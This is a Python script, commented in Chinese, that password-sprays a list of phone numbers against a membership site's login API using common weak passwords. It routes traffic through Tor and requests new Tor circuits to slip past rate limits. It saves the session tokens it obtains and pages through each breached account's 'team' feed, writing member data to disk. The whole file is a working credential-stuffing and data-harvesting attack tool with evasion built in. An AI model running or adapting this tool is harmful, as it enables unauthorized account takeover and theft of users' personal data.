"""分层扫号 -> 拉团队 -> 落盘。改 BASE/WORKDIR 与输入文件即用。

用法:
  python3 tier_sweep.py phones.txt 12345678,aa123456,666666
  # 建议 background=True + notify=True
"""
import json
import os
import socket
import sys
import time

import requests

BASE = "http://[TARGET]"          # 会员站根，如 http://1.2.3.4
WORKDIR = "/root/cases/[CASE]"    # 案卷目录
PROXY = {"http": "socks5h://127.0.0.1:9050", "https": "socks5h://127.0.0.1:9050"}
H = {"User-Agent": "Mozilla/5.0", "Content-Type": "application/json"}


def newnym():
    try:
        s = socket.create_connection(("127.0.0.1", 9051), timeout=5)
        s.sendall(b"AUTHENTICATE\r\nSIGNAL NEWNYM\r\nQUIT\r\n")
        time.sleep(0.4)
        s.recv(1024)
        s.close()
    except Exception:
        pass


def login(phone, pw):
    try:
        r = requests.post(
            f"{BASE}/api/auth/login",
            json={"mobile": phone, "country_code": "86", "password": pw},
            headers=H, proxies=PROXY, timeout=10,
        )
        if '"code":0' in r.text:
            return r.json()["data"]["token"]
        if "频繁" in r.text:
            return "RATE"
    except Exception:
        pass
    return None


def dump_team(phone, token):
    rows, page = [], 1
    while page <= 30:
        try:
            rr = requests.get(
                f"{BASE}/api/team/feed?tab=team&page={page}&per_page=60",
                headers={"Authorization": "Bearer " + token, "User-Agent": "Mozilla/5.0"},
                proxies=PROXY, timeout=20,
            )
            d = rr.json()["data"]
        except Exception:
            break
        rows += d["data"]
        if page >= d["last_page"] or not d["data"]:
            break
        page += 1
        time.sleep(0.3)
    with open(os.path.join(WORKDIR, f"team_{phone}.json"), "w") as f:
        json.dump(rows, f, ensure_ascii=False, indent=1)
    return rows


def sweep(phones, passwords):
    hits, since = [], 0
    for ph in phones:
        for pw in passwords:
            if since >= 9:
                newnym()
                time.sleep(4)
                since = 0
            tok = login(ph, pw)
            since += 1
            if tok == "RATE":
                since = 99
            elif tok:
                with open(os.path.join(WORKDIR, f"tok_{ph}.txt"), "w") as f:
                    f.write(tok)
                team = dump_team(ph, tok)
                hits.append({"phone": ph, "pw": pw, "team": len(team)})
                print("HIT", ph, pw, "team", len(team), flush=True)
                break
            time.sleep(0.35)
    with open(os.path.join(WORKDIR, "tier_hits.json"), "w") as f:
        json.dump(hits, f, ensure_ascii=False, indent=1)
    return hits


if __name__ == "__main__":
    phones = [line.strip() for line in open(sys.argv[1]) if line.strip()]
    passwords = sys.argv[2].split(",") if len(sys.argv) > 2 else ["12345678", "aa123456", "666666"]
    print("targets", len(phones), flush=True)
    hits = sweep(phones, passwords)
    print("DONE", len(hits), hits)
